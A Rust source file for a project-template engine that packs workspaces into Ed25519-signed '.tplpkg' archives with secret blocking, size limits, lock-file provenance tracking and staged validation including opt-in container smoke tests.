//! Living `.tplpkg` template engine:
//! - Secret-safe `.tplpkg` (`.tar.zst`) packing
//! - Zero-write dry-run preview with Zip-Slip / symlink / script hook detection
//! - Initial import with `.template-lock.json` provenance tracking
//! - Copier-inspired non-destructive living upgrade preserving user business code

use std::collections::{BTreeMap, BTreeSet};
use std::fs::{self, File};
use std::io::{BufReader, Read};
use std::path::{Path, PathBuf};

use base64::{Engine as _, engine::general_purpose::STANDARD as B64};
use chrono::Utc;
use ring::rand::SystemRandom;
use ring::signature::{ED25519, Ed25519KeyPair, KeyPair, UnparsedPublicKey};
use serde::{Deserialize, Serialize};
use uuid::Uuid;
use walkdir::WalkDir;
use wpmmcc_env_providers::redact_secrets;
use wpmmcc_protocol::{
    ProjectMode, ProjectProfile, TemplateConflictItem, TemplateImportReport, TemplateManifest,
    TemplateLockSummary, TemplateMigrations, TemplatePendingRename, TemplatePreviewReport,
    TemplateRenameRule, TemplateSmokeResult, TemplateUpgradeReport, TemplateValidateReport,
    TemplateValidationLevel, TemplateWizardField, ValidationBundle, WizardVisibleWhen, WpmmccProject,
    normalize_template_category_pair, parse_and_validate_run_manifest,
};

#[path = "template_lc.rs"]
mod template_lc;

#[path = "template_escaping.rs"]
mod template_escaping;

use template_lc::{detect_container_engine_summary, run_env_live_smoke_harness};
#[cfg(test)]
use template_lc::select_env_live_services;

use crate::fs_atomic::{read_file_mode, sha256_file_streaming};
use crate::lock::ProjectWriteLock;
use crate::{
    PmError, atomic_write_bytes_in_sandbox, atomic_write_bytes_in_sandbox_with_mode, checkpoint,
    create_dir_in_sandbox, dir_has_entries, is_forbidden_container_blob_path,
    is_workspace_excluded, normalize_safe_rel_path, normalize_workspace_rel_path,
    remove_file_in_sandbox, render_agents_md, render_charter_md, render_constitution_md,
    render_default_run_json, render_default_skill_md, render_default_workspace_toml,
    resolve_sandbox_path_no_symlink, sha256_hex, slugify_name, validate_safe_id,
};

const TEMPLATE_LOCK_FILE: &str = ".template-lock.json";
const TPLPKG_SIG_VERIFY_FAILED_WARNING: &str =
    "模板包 Ed25519 签名或内容 BLAKE3 摘要校验失败（疑似供应链篡改）";
const SUPPORTED_WIZARD_FIELD_TYPES: &[&str] =
    &["string", "integer", "number", "boolean", "select"];

pub const DEFAULT_MAX_TPLPKG_ARCHIVE_BYTES: u64 = wpmmcc_protocol::MAX_TPLPKG_ARCHIVE_BYTES as u64;
pub const DEFAULT_MAX_TPLPKG_ENTRY_BYTES: u64 = 16 * 1024 * 1024; // 16 MiB single uncompressed entry
pub const DEFAULT_MAX_TPLPKG_TOTAL_UNCOMPRESSED_BYTES: u64 = 128 * 1024 * 1024; // 128 MiB total uncompressed
pub const DEFAULT_MAX_TPLPKG_ENTRIES: usize = 10_000;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct TemplateArchiveBounds {
    max_archive_bytes: u64,
    max_entry_bytes: u64,
    max_total_uncompressed_bytes: u64,
    max_entries: usize,
}

impl Default for TemplateArchiveBounds {
    fn default() -> Self {
        Self {
            max_archive_bytes: DEFAULT_MAX_TPLPKG_ARCHIVE_BYTES,
            max_entry_bytes: DEFAULT_MAX_TPLPKG_ENTRY_BYTES,
            max_total_uncompressed_bytes: DEFAULT_MAX_TPLPKG_TOTAL_UNCOMPRESSED_BYTES,
            max_entries: DEFAULT_MAX_TPLPKG_ENTRIES,
        }
    }
}

struct BoundedRead<R> {
    inner: R,
    read: u64,
    limit: u64,
    err_msg: String,
}

impl<R: Read> Read for BoundedRead<R> {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        let n = self.inner.read(buf)?;
        self.read = self.read.saturating_add(n as u64);
        if self.read > self.limit {
            return Err(std::io::Error::new(
                std::io::ErrorKind::InvalidData,
                self.err_msg.clone(),
            ));
        }
        Ok(n)
    }
}

/// Workspace `.template-lock.json` binding.
///
/// COMP-01-REMAIN: unknown JSON keys are preserved via `extra_unknown_fields` so
/// upgrade / re-write never silently drops forward-compat lock fields.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TemplateLock {
    pub schema_version: String,
    pub template_id: String,
    pub template_version: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub primary_category: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub category: Option<String>,
    pub source_path: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub origin_kind: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub logical_source: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub signer_public_key_b64: Option<String>,
    pub managed_files: BTreeMap<String, String>,
    pub updated_at: String,
    #[serde(default)]
    pub wizard_answers: BTreeMap<String, String>,
    #[serde(default)]
    pub pending_target_version: Option<String>,
    #[serde(default)]
    pub pending_managed_paths: Vec<String>,
    #[serde(default)]
    pub removed_managed_paths: Vec<String>,
    #[serde(default)]
    pub pending_renames: Vec<TemplateRenameRule>,
    /// Residual map for unknown `.template-lock.json` keys (forward-compat).
    #[serde(flatten, default, skip_serializing_if = "BTreeMap::is_empty")]
    pub extra_unknown_fields: BTreeMap<String, serde_json::Value>,
}

/// Accept only `1.x` schema versions for template lock / manifest (COMP-01 / compatibility.md).
fn ensure_template_schema_version_1x(schema_version: &str, what: &str) -> Result<(), PmError> {
    let trimmed = schema_version.trim();
    let major = trimmed.split('.').next().unwrap_or("");
    if major == "1" && !trimmed.is_empty() {
        Ok(())
    } else {
        Err(PmError::InvalidParam(format!(
            "{what} schema_version `{trimmed}` 不受支持（仅接受 1.x）；请升级 wpmmcc-dev 或修正文件版本字段"
        )))
    }
}

/// Read `.template-lock.json` provenance summary for `project_root` if present and valid.
pub fn read_template_lock_summary(project_root: &Path) -> Option<TemplateLockSummary> {
    let raw = fs::read_to_string(project_root.join(TEMPLATE_LOCK_FILE)).ok()?;
    let lock: TemplateLock = serde_json::from_str(&raw).ok()?;
    ensure_template_schema_version_1x(&lock.schema_version, ".template-lock.json").ok()?;
    let (resolved_primary, resolved_cat) = if lock.primary_category.is_some() || lock.category.is_some() {
        let (p, c) = normalize_template_category_pair(
            lock.primary_category.as_deref(),
            lock.category.as_deref(),
        );
        (Some(p), Some(c))
    } else {
        (None, None)
    };
    Some(TemplateLockSummary {
        template_id: lock.template_id,
        template_version: lock.template_version,
        primary_category: resolved_primary,
        category: resolved_cat,
        origin_kind: lock.origin_kind,
        logical_source: lock.logical_source,
        source_path: lock.source_path,
        managed_files_count: lock.managed_files.len().min(u32::MAX as usize) as u32,
        signer_public_key_b64: lock.signer_public_key_b64,
        pending_target_version: lock.pending_target_version,
    })
}

/// Options controlling `.tplpkg` packing (clean skeleton stripping & managed path extension).
#[derive(Debug, Clone)]
pub struct TemplatePackOptions {
    pub clean_skeleton: bool,
    pub extra_managed_paths: Vec<String>,
    pub include_deploy_managed: bool,
    pub migrations: Option<TemplateMigrations>,
    pub primary_category: Option<String>,
    pub category: Option<String>,
    pub custom_wizard_fields: Vec<TemplateWizardField>,
}

impl Default for TemplatePackOptions {
    fn default() -> Self {
        Self {
            clean_skeleton: false,
            extra_managed_paths: Vec::new(),
            include_deploy_managed: true,
            migrations: None,
            primary_category: None,
            category: None,
            custom_wizard_fields: Vec::new(),
        }
    }
}

/// Options controlling `.tplpkg` import (overwrite, signature enforcement, wizard answers, provenance).
#[derive(Debug, Clone)]
pub struct TemplateImportOptions {
    pub overwrite: bool,
    pub require_signature: bool,
    pub wizard_answers: BTreeMap<String, String>,
    pub origin_kind: Option<String>,
    pub logical_source: Option<String>,
    pub primary_category: Option<String>,
    pub category: Option<String>,
    /// STAB-03: when overwriting a non-empty dir whose `wpmmcc.json` is corrupt/unparseable,
    /// default is fail-closed (do not mint a new `project_id`). Set true only with explicit operator intent.
    pub allow_mint_new_identity_on_corrupt: bool,
    /// IMP-06-NARROW: quarantine auto-run hooks (tasks/husky/workflows/envrc/…) under
    /// `.wpmmcc-dev/quarantine/` instead of writing them in-place. Official/trusted imports
    /// should set this `false`.
    pub quarantine_auto_run_hooks: bool,
}

impl Default for TemplateImportOptions {
    fn default() -> Self {
        Self {
            overwrite: false,
            require_signature: false,
            wizard_answers: BTreeMap::new(),
            origin_kind: None,
            logical_source: None,
            primary_category: None,
            category: None,
            allow_mint_new_identity_on_corrupt: false,
            // Fail-closed for local/third-party imports; official instantiate opts out.
            quarantine_auto_run_hooks: true,
        }
    }
}

/// Options controlling living `.tplpkg` upgrade (conflict acceptance, opt-in managed paths, deletions, renames, wizard overrides).
#[derive(Debug, Clone, Default)]
pub struct TemplateUpgradeOptions {
    pub accept_conflicts: Vec<String>,
    pub accept_new_managed_paths: Vec<String>,
    pub accept_delete_paths: Vec<String>,
    pub accept_renames: Vec<String>,
    pub wizard_answers: BTreeMap<String, String>,
    pub enforce_same_signer: bool,
    pub allow_signer_change: bool,
    /// IMP-10: official signer-continuity exemption from `index.sqlite` origin
    /// (`official_template`) or a verified official signature path — **never** from
    /// editable lock `origin_kind`.
    pub trusted_official_origin: bool,
}

/// Default scaffold files owned by living template upgrades (never user business code).
pub fn default_managed_paths() -> Vec<String> {
    vec![
        "workspace.toml".to_string(),
        "run.json".to_string(),
        "AGENTS.md".to_string(),
        ".agents/skills/wpmmcc-workflow/SKILL.md".to_string(),
        "standards/constitution.md".to_string(),
        ".env.prod.example".to_string(),
    ]
}

fn is_safe_template_manageable_path(rel_posix: &str) -> bool {
    default_managed_paths().iter().any(|p| p == rel_posix)
        || rel_posix.starts_with("deploy/")
        || rel_posix.starts_with(".agents/")
        || rel_posix.starts_with("standards/")
        || rel_posix == "specs/charter.md"
}

fn is_clean_skeleton_excluded(rel_posix: &str) -> bool {
    rel_posix == "wpmmcc.json"
        || (rel_posix.starts_with("board/") && rel_posix.ends_with(".json"))
        || (rel_posix.starts_with("issues/") && rel_posix.ends_with(".json"))
        || (rel_posix.starts_with("decisions/") && rel_posix.ends_with(".json"))
        || rel_posix.starts_with("changes/")
}

fn parameterize_governance_file(
    rel_posix: &str,
    bytes: Vec<u8>,
    src_project: Option<&WpmmccProject>,
) -> Vec<u8> {
    let Some(proj) = src_project else {
        return bytes;
    };
    let Ok(text) = std::str::from_utf8(&bytes) else {
        return bytes;
    };
    let src_name = proj.name.trim();
    let src_slug = proj.slug.trim();
    let can_rep_name = !src_name.is_empty() && src_name != "{{project_name}}";
    let can_rep_slug = !src_slug.is_empty() && src_slug != "{{project_slug}}";

    if rel_posix == "workspace.toml" {
        let mut out_lines = Vec::new();
        for line in text.lines() {
            let trimmed = line.trim_start();
            let structural = [
                "schema_version",
                "profile",
                "provider",
                "id",
                "workdir",
                "compose_file",
                "compose_service",
            ]
            .iter()
            .any(|key| {
                trimmed
                    .strip_prefix(key)
                    .is_some_and(|rest| rest.starts_with(' ') || rest.starts_with('='))
            });
            if structural {
                out_lines.push(line.to_string());
                continue;
            }
            let mut updated = line.to_string();
            if can_rep_slug {
                updated = updated.replace(src_slug, "{{project_slug}}");
            }
            if can_rep_name && src_name != src_slug {
                updated = updated.replace(src_name, "{{project_name}}");
            }
            out_lines.push(updated);
        }
        let mut out = out_lines.join("\n");
        if text.ends_with('\n') {
            out.push('\n');
        }
        return out.into_bytes();
    }

    if matches!(
        rel_posix,
        "AGENTS.md" | "specs/charter.md" | "standards/constitution.md"
    ) {
        let mut out = text.to_string();
        if can_rep_name && can_rep_slug && src_name != src_slug {
            if src_name.len() >= src_slug.len() {
                out = out.replace(src_name, "{{project_name}}");
                out = out.replace(src_slug, "{{project_slug}}");
            } else {
                out = out.replace(src_slug, "{{project_slug}}");
                out = out.replace(src_name, "{{project_name}}");
            }
        } else if can_rep_name {
            out = out.replace(src_name, "{{project_name}}");
        } else if can_rep_slug {
            out = out.replace(src_slug, "{{project_slug}}");
        }
        return out.into_bytes();
    }

    bytes
}

/// Pack a clean local workspace into a cryptographically Ed25519-signed `.tplpkg` archive
/// after blocking any leaked secrets.
pub fn pack_template(
    project_root: &Path,
    output_path: &Path,
    template_id: &str,
    name: &str,
    version: &str,
    description: &str,
) -> Result<TemplateManifest, PmError> {
    pack_template_with_options(
        project_root,
        output_path,
        template_id,
        name,
        version,
        description,
        None,
        &TemplatePackOptions::default(),
    )
}

/// Pack a clean local workspace into a `.tplpkg` archive signed with an Ed25519 keypair
/// (generating an author keypair when `pkcs8_opt` is `None`).
pub fn pack_template_signed(
    project_root: &Path,
    output_path: &Path,
    template_id: &str,
    name: &str,
    version: &str,
    description: &str,
    pkcs8_opt: Option<&[u8]>,
) -> Result<TemplateManifest, PmError> {
    pack_template_with_options(
        project_root,
        output_path,
        template_id,
        name,
        version,
        description,
        pkcs8_opt,
        &TemplatePackOptions::default(),
    )
}

/// Pack a local workspace into a signed `.tplpkg` archive with configurable skeleton hygiene and managed paths.
#[allow(clippy::too_many_arguments)]
pub fn pack_template_with_options(
    project_root: &Path,
    output_path: &Path,
    template_id: &str,
    name: &str,
    version: &str,
    description: &str,
    pkcs8_opt: Option<&[u8]>,
    opts: &TemplatePackOptions,
) -> Result<TemplateManifest, PmError> {
    let clean_id = validate_safe_id(template_id, "template_id")?;
    let clean_name = name.trim();
    if clean_name.is_empty() {
        return Err(PmError::InvalidParam("模板名称不能为空".to_string()));
    }
    let clean_ver = version.trim();
    if clean_ver.is_empty() {
        return Err(PmError::InvalidParam("模板版本号不能为空".to_string()));
    }

    let keypair = match pkcs8_opt {
        Some(pkcs8) => Ed25519KeyPair::from_pkcs8(pkcs8)
            .map_err(|_| PmError::InvalidParam("无效的模板 Ed25519 PKCS#8 签名私钥".to_string()))?,
        None => {
            let rng = SystemRandom::new();
            let doc = Ed25519KeyPair::generate_pkcs8(&rng)
                .map_err(|_| PmError::ArchiveError("生成模板签名 Ed25519 密钥对失败".to_string()))?;
            Ed25519KeyPair::from_pkcs8(doc.as_ref())
                .map_err(|_| PmError::ArchiveError("解析模板签名 Ed25519 密钥对失败".to_string()))?
        }
    };

    let canonical_root = fs::canonicalize(project_root)?;
    let src_project: Option<WpmmccProject> = fs::read_to_string(canonical_root.join("wpmmcc.json"))
        .ok()
        .and_then(|raw| serde_json::from_str::<WpmmccProject>(&raw).ok());
    let profile = src_project
        .as_ref()
        .map(|p| p.profile)
        .unwrap_or_else(|| load_project_profile(&canonical_root));

    let mut files = collect_template_source_files(&canonical_root)?;
    files.sort_by(|a, b| a.0.cmp(&b.0));

    // Secret firewall & snapshot bytes into memory so hashed bytes match archived bytes identically.
    let mut scaffold_entries: Vec<(String, Vec<u8>)> = Vec::with_capacity(files.len());
    // COMP-02: preserve executable bit as 0755 vs 0644 (setuid/setgid stripped).
    let mut scaffold_modes: BTreeMap<String, u32> = BTreeMap::new();
    let mut custom_wizard_bytes: Option<Vec<u8>> = None;
    for (rel_posix, abs_path) in &files {
        if is_forbidden_container_blob_path(rel_posix) {
            return Err(PmError::SecurityBlocked(format!(
                "禁止将容器镜像/OCI 导出物打入模板: `{rel_posix}`（模板只允许配置与骨架源码）"
            )));
        }
        if rel_posix == "wizard.schema.json" {
            let bytes = fs::read(abs_path)?;
            if let Ok(text) = std::str::from_utf8(&bytes)
                && text.lines().any(|line| redact_secrets(line) != line)
            {
                return Err(PmError::SecretDetected(
                    "文件 `wizard.schema.json` 含疑似明文密钥，禁止打包进可分发模板".to_string(),
                ));
            }
            let _: serde_json::Value = serde_json::from_slice(&bytes).map_err(|e| {
                PmError::InvalidParam(format!("wizard.schema.json 不是合法 JSON: {e}"))
            })?;
            custom_wizard_bytes = Some(bytes);
            continue;
        }
        if opts.clean_skeleton && is_clean_skeleton_excluded(rel_posix) {
            continue;
        }
        let mut bytes = fs::read(abs_path)?;
        if let Ok(text) = std::str::from_utf8(&bytes)
            && text.lines().any(|line| redact_secrets(line) != line)
        {
            return Err(PmError::SecretDetected(format!(
                "文件 `{rel_posix}` 含疑似明文密钥，禁止打包进可分发模板"
            )));
        }
        // Q8: never leak author project baseline (or identity noise) via packed wpmmcc.json.
        if rel_posix == "wpmmcc.json"
            && let Ok(mut proj) = serde_json::from_slice::<WpmmccProject>(&bytes)
        {
            proj.code_baseline = None;
            bytes = format!("{}\n", serde_json::to_string_pretty(&proj)?).into_bytes();
        }
        if opts.clean_skeleton {
            bytes = parameterize_governance_file(rel_posix, bytes, src_project.as_ref());
        }
        let mode = sanitize_tplpkg_mode(read_file_mode(abs_path).unwrap_or(0o644));
        scaffold_modes.insert(rel_posix.clone(), mode);
        scaffold_entries.push((rel_posix.clone(), bytes));
    }

    // Build managed_paths: default governance + existing `deploy/*` + safe `extra_managed_paths`.
    let mut managed_paths = default_managed_paths();
    let mut managed_seen: BTreeSet<String> = managed_paths.iter().cloned().collect();
    if opts.include_deploy_managed {
        for (rel_posix, _) in &scaffold_entries {
            if rel_posix.starts_with("deploy/") && managed_seen.insert(rel_posix.clone()) {
                managed_paths.push(rel_posix.clone());
            }
        }
    }
    for extra in &opts.extra_managed_paths {
        let trimmed = extra.trim();
        if trimmed.is_empty() {
            continue;
        }
        let norm = normalize_safe_rel_path(Path::new(trimmed))?;
        if !is_safe_template_manageable_path(&norm) {
            return Err(PmError::SecurityBlocked(format!(
                "extra_managed_paths 禁止将业务代码路径 `{norm}` 纳入模板托管"
            )));
        }
        if managed_seen.insert(norm.clone()) {
            managed_paths.push(norm);
        }
    }

    // Validate optional migrations.renames[] rules before packing.
    let mut normalized_migrations: Option<TemplateMigrations> = None;
    if let Some(ref mig) = opts.migrations {
        let mut clean_renames = Vec::with_capacity(mig.renames.len());
        for r in &mig.renames {
            let from_norm = normalize_safe_rel_path(Path::new(r.from.trim()))?;
            let to_norm = normalize_safe_rel_path(Path::new(r.to.trim()))?;
            if from_norm == to_norm {
                return Err(PmError::InvalidParam(format!(
                    "模板迁移重命名规则无效 (`from` == `to`: `{from_norm}`)"
                )));
            }
            if !is_safe_template_manageable_path(&from_norm)
                || !is_safe_template_manageable_path(&to_norm)
            {
                return Err(PmError::SecurityBlocked(format!(
                    "migrations.renames 禁止重命名非受控业务代码路径: `{from_norm}` -> `{to_norm}`"
                )));
            }
            clean_renames.push(TemplateRenameRule {
                from: from_norm,
                to: to_norm,
            });
        }
        if !clean_renames.is_empty() {
            normalized_migrations = Some(TemplateMigrations {
                renames: clean_renames,
            });
        }
    }

    let (manifest_primary_cat, manifest_cat) = if opts.primary_category.is_some()
        || opts.category.is_some()
    {
        let (p, c) = normalize_template_category_pair(
            opts.primary_category.as_deref(),
            opts.category.as_deref(),
        );
        (Some(p), Some(c))
    } else {
        (None, None)
    };

    let mut manifest = TemplateManifest {
        schema_version: "1.0".to_string(),
        template_id: clean_id,
        name: clean_name.to_string(),
        version: clean_ver.to_string(),
        profile,
        primary_category: manifest_primary_cat,
        category: manifest_cat,
        description: description.trim().to_string(),
        author: "local-author".to_string(),
        managed_paths,
        created_at: Utc::now().to_rfc3339(),
        content_blake3: None,
        signer_public_key_b64: None,
        signature_b64: None,
        migrations: normalized_migrations,
        extra_unknown_fields: BTreeMap::new(),
    };

    let wizard_bytes = match custom_wizard_bytes {
        Some(wb) => wb,
        None => {
            let mut required_keys = vec!["project_name".to_string()];
            let mut props = serde_json::Map::new();
            props.insert(
                "project_name".to_string(),
                serde_json::json!({
                    "type": "string",
                    "title": "项目名称",
                    "default": manifest.name
                }),
            );
            props.insert(
                "profile".to_string(),
                serde_json::json!({
                    "type": "string",
                    "title": "项目领域类型",
                    "default": manifest.profile.as_str()
                }),
            );
            for wf in &opts.custom_wizard_fields {
                let key = wf.key.trim();
                if key.is_empty() || key == "project_name" || key == "profile" {
                    continue;
                }
                let clean_type = match wf.field_type.trim() {
                    "integer" | "number" | "boolean" => wf.field_type.trim(),
                    _ => "string",
                };
                let mut schema_obj = serde_json::Map::new();
                schema_obj.insert("type".to_string(), serde_json::Value::String(clean_type.to_string()));
                let title = if wf.title.trim().is_empty() { key } else { wf.title.trim() };
                schema_obj.insert("title".to_string(), serde_json::Value::String(title.to_string()));
                if let Some(ref def) = wf.default_value
                    && !def.trim().is_empty()
                {
                    schema_obj.insert("default".to_string(), serde_json::Value::String(def.trim().to_string()));
                }
                if !wf.options.is_empty() {
                    schema_obj.insert(
                        "enum".to_string(),
                        serde_json::Value::Array(
                            wf.options.iter().map(|s| serde_json::Value::String(s.clone())).collect(),
                        ),
                    );
                }
                if let Some(ref pat) = wf.pattern
                    && !pat.trim().is_empty()
                {
                    schema_obj.insert("pattern".to_string(), serde_json::Value::String(pat.trim().to_string()));
                }
                if let Some(min_len) = wf.min_length {
                    schema_obj.insert("minLength".to_string(), serde_json::Value::from(min_len));
                }
                props.insert(key.to_string(), serde_json::Value::Object(schema_obj));
                if wf.required && !required_keys.iter().any(|k| k == key) {
                    required_keys.push(key.to_string());
                }
            }
            let wizard_schema = serde_json::json!({
                "$schema": "https://json-schema.org/draft/2020-12/schema",
                "title": manifest.name,
                "type": "object",
                "required": required_keys,
                "properties": props
            });
            serde_json::to_vec_pretty(&wizard_schema)?
        }
    };

    let content_blake3 =
        compute_template_content_blake3(&manifest, Some(&wizard_bytes), &scaffold_entries);
    let sign_msg =
        canonical_tplpkg_signing_message(&manifest.template_id, &manifest.version, &content_blake3);
    let sig = keypair.sign(sign_msg.as_bytes());
    manifest.content_blake3 = Some(content_blake3);
    manifest.signer_public_key_b64 = Some(B64.encode(keypair.public_key().as_ref()));
    manifest.signature_b64 = Some(B64.encode(sig.as_ref()));

    if let Some(parent) = output_path.parent() {
        fs::create_dir_all(parent)?;
    }
    let parent = output_path.parent().unwrap_or_else(|| Path::new("."));
    let tmp_path = parent.join(format!(".tplpkg.{}.tmp", Uuid::new_v4()));

    {
        let out_file = File::create(&tmp_path)?;
        let encoder = zstd::stream::Encoder::new(out_file, 3)
            .map_err(|e| PmError::ArchiveError(format!("初始化 zstd 编码器失败: {e}")))?;
        let mut builder = tar::Builder::new(encoder);

        let manifest_bytes = serde_json::to_vec_pretty(&manifest)?;
        append_in_memory_file(&mut builder, "template.json", &manifest_bytes, 0o644)?;
        append_in_memory_file(&mut builder, "wizard.schema.json", &wizard_bytes, 0o644)?;

        for (rel_posix, bytes) in &scaffold_entries {
            let mode = scaffold_modes
                .get(rel_posix)
                .copied()
                .unwrap_or(0o644);
            append_in_memory_file(
                &mut builder,
                &format!("scaffold/{rel_posix}"),
                bytes,
                mode,
            )?;
        }

        let encoder = builder
            .into_inner()
            .map_err(|e| PmError::ArchiveError(format!("封装模板归档失败: {e}")))?;
        encoder
            .finish()
            .map_err(|e| PmError::ArchiveError(format!("完成 zstd 模板流失败: {e}")))?;
    }

    fs::rename(&tmp_path, output_path)?;
    Ok(manifest)
}

/// Inspect a `.tplpkg` archive in memory without touching target workspace files.
pub fn preview_template(tplpkg_path: &Path) -> Result<TemplatePreviewReport, PmError> {
    if !tplpkg_path.is_file() {
        return Err(PmError::NotFound(format!(
            "模板包不存在: {}",
            tplpkg_path.display()
        )));
    }
    let parsed = inspect_archive_file(tplpkg_path)?;
    Ok(parsed.report)
}

/// Parser-contract version attested inside Validation Bundles (bump when recipe rules change).
pub const PARSER_CONTRACT_VERSION: &str = "1.1";

/// Validation Bundle schema version.
pub const VALIDATION_BUNDLE_SCHEMA_VERSION: &str = "1.0";

/// Run publish-gate validation for a `.tplpkg` and emit a `ValidationBundle`.
///
/// - **L-A / static**: preview + recipe validity (no write).
/// - **L-B / instantiate**: temporary import + load `workspace.toml` / `wpmmcc.json`.
/// - **L-C / env_live**: L-B + container engine + compose pull/up/health/digest/down `-v`
///   when `WPMMCC_VALIDATE_LC_SMOKE=1` (explicit opt-in only; `CI=true` alone does not enable);
///   otherwise Fail-Closed (Q10 / W2.4). Smoke never grants B3 project exec trust.
pub fn validate_template(
    tplpkg_path: &Path,
    level: TemplateValidationLevel,
    wizard_answers: &BTreeMap<String, String>,
) -> Result<TemplateValidateReport, PmError> {
    if !tplpkg_path.is_file() {
        return Err(PmError::NotFound(format!(
            "模板包不存在: {}",
            tplpkg_path.display()
        )));
    }

    let mut errors: Vec<String> = Vec::new();
    let mut warnings: Vec<String> = Vec::new();
    let mut smoke_results: Vec<TemplateSmokeResult> = Vec::new();

    let package_sha256 = sha256_file_streaming(tplpkg_path)?;
    let preview = preview_template(tplpkg_path)?;
    let package_blake3 = preview.manifest.content_blake3.clone();

    if !preview.safe_to_import {
        errors.push("L-A: 模板安全预览未通过（safe_to_import=false）".to_string());
    }
    if !preview.recipe_valid {
        errors.push("L-A: 配方解析失败（recipe_valid=false）".to_string());
    }
    for w in &preview.safety_warnings {
        warnings.push(format!("preview: {w}"));
    }

    let mut recipe_valid = preview.recipe_valid && preview.safe_to_import;

    if level.rank() >= TemplateValidationLevel::Instantiate.rank() {
        match run_instantiate_harness(tplpkg_path, wizard_answers) {
            Ok(inst_warnings) => warnings.extend(inst_warnings),
            Err(e) => {
                recipe_valid = false;
                errors.push(format!("L-B: 临时实例化失败: {e}"));
            }
        }
    }

    let floating = preview
        .safety_warnings
        .iter()
        .filter(|w| w.contains("浮动镜像标签"))
        .cloned()
        .collect::<Vec<_>>();
    if level == TemplateValidationLevel::EnvLive && !floating.is_empty() {
        for w in &floating {
            errors.push(format!("L-A/S1-12: {w}"));
        }
    }

    // Engine probing belongs only to L-C. L-A/L-B remain static and must not hang on a daemon.
    let mut engine_info = None;
    if level == TemplateValidationLevel::EnvLive && errors.is_empty() {
        engine_info = detect_container_engine_summary();
        match engine_info.clone() {
            None => {
                errors.push(
                    "L-C: 未检测到可用的本机 Docker，无法完成环境验证（Fail-Closed）".to_string(),
                );
                smoke_results.push(smoke_failure("_engine", "local container engine missing"));
            }
            Some((engine, _)) if !lc_smoke_enabled() => {
                warnings.push(format!(
                    "L-C: 检测到引擎 `{engine}`；未设置 WPMMCC_VALIDATE_LC_SMOKE=1（跳过真实 smoke）"
                ));
                errors.push(
                    "L-C: 未启用 smoke（需显式设置 WPMMCC_VALIDATE_LC_SMOKE=1；CI=true 不再自动开启）"
                        .to_string(),
                );
                smoke_results.push(smoke_failure(
                    "_harness",
                    format!("lc smoke not opted-in; engine={engine}"),
                ));
            }
            Some((engine, _)) => {
                warnings.push(format!("L-C: 使用本机引擎 `{engine}` 执行 Compose smoke"));
                match run_env_live_smoke_harness(tplpkg_path, wizard_answers, &engine) {
                    Ok(results) => {
                        if results.is_empty() {
                            errors.push(
                                "L-C: 当前验证器没有可运行的 Compose 服务；只能证明 L-B 实例化"
                                    .to_string(),
                            );
                        }
                        for r in &results {
                            if !r.passed {
                                errors.push(format!(
                                    "L-C: 服务 `{}` smoke 失败: {}",
                                    r.service_id,
                                    r.detail.as_deref().unwrap_or("unknown")
                                ));
                            }
                        }
                        smoke_results.extend(results);
                    }
                    Err(e) => {
                        errors.push(format!("L-C: smoke harness 失败: {e}"));
                        smoke_results.push(smoke_failure("_harness", e.to_string()));
                    }
                }
            }
        }
    }

    let passed = errors.is_empty() && recipe_valid;
    let mut host = BTreeMap::new();
    host.insert("os".to_string(), std::env::consts::OS.to_string());
    host.insert("arch".to_string(), std::env::consts::ARCH.to_string());
    if let Some((engine, version)) = engine_info {
        host.insert("engine".to_string(), engine);
        host.insert("engine_version".to_string(), version);
    }

    let mut bundle = ValidationBundle {
        schema_version: VALIDATION_BUNDLE_SCHEMA_VERSION.to_string(),
        template_id: preview.manifest.template_id.clone(),
        version: preview.manifest.version.clone(),
        package_sha256,
        package_blake3,
        level,
        recipe_valid,
        parser_contract_version: PARSER_CONTRACT_VERSION.to_string(),
        host,
        smoke_results,
        created_at: Utc::now().to_rfc3339(),
        // This remains unsigned local evidence until a separately pinned verifier signs it.
        client_attestation: Some(format!(
            "wpmmcc-local-validate;level={};passed={passed};signed=false",
            level.as_str()
        )),
        warnings: warnings.clone(),
    };

    if passed && level == TemplateValidationLevel::EnvLive {
        sign_validation_bundle_from_configured_verifier(&mut bundle)?;
    }

    Ok(TemplateValidateReport {
        bundle,
        passed,
        errors,
    })
}

fn sign_validation_bundle_from_configured_verifier(
    bundle: &mut ValidationBundle,
) -> Result<(), PmError> {
    let Ok(encoded) = std::env::var("WPMMCC_TEMPLATE_VALIDATION_SIGNING_KEY_PKCS8_B64") else {
        return Ok(());
    };
    let invalid = || {
        PmError::SecurityBlocked(
            "L-C 验证器签名密钥无效；不会导出伪签名证据".to_string(),
        )
    };
    let pkcs8 = B64.decode(encoded.trim()).map_err(|_| invalid())?;
    let keypair = Ed25519KeyPair::from_pkcs8(&pkcs8).map_err(|_| invalid())?;
    let public_key = keypair.public_key().as_ref();
    let key_id = sha256_hex(public_key);
    let message = wpmmcc_protocol::validation_attestation_message(bundle)?;
    let signature = keypair.sign(&message);
    bundle.client_attestation = Some(wpmmcc_protocol::format_validation_attestation(
        &key_id,
        &B64.encode(signature.as_ref()),
    ));
    Ok(())
}

/// Opt-in compose smoke: **only** `WPMMCC_VALIDATE_LC_SMOKE=1|true|yes|on`.
///
/// `CI=true` alone must **not** enable smoke (AGT-01): generic CI env vars must not open a
/// compose-exec path that skips the B3 project trust gate. CI jobs that need L-C must set
/// `WPMMCC_VALIDATE_LC_SMOKE=1` explicitly. Smoke always runs in an ephemeral temp dir and
/// never writes `exec_trusted_by_human` / project index trust.
fn lc_smoke_enabled() -> bool {
    lc_smoke_enabled_from_env(std::env::var("WPMMCC_VALIDATE_LC_SMOKE").ok().as_deref())
}

fn lc_smoke_enabled_from_env(smoke_flag: Option<&str>) -> bool {
    match smoke_flag {
        Some(v) => {
            let t = v.trim().to_ascii_lowercase();
            matches!(t.as_str(), "1" | "true" | "yes" | "on")
        }
        None => false,
    }
}

fn smoke_failure(service_id: &str, detail: impl Into<String>) -> TemplateSmokeResult {
    TemplateSmokeResult {
        service_id: service_id.to_string(),
        passed: false,
        detail: Some(detail.into()),
        image_ref: None,
        image_digest: None,
        containers: Vec::new(),
        readiness: None,
    }
}

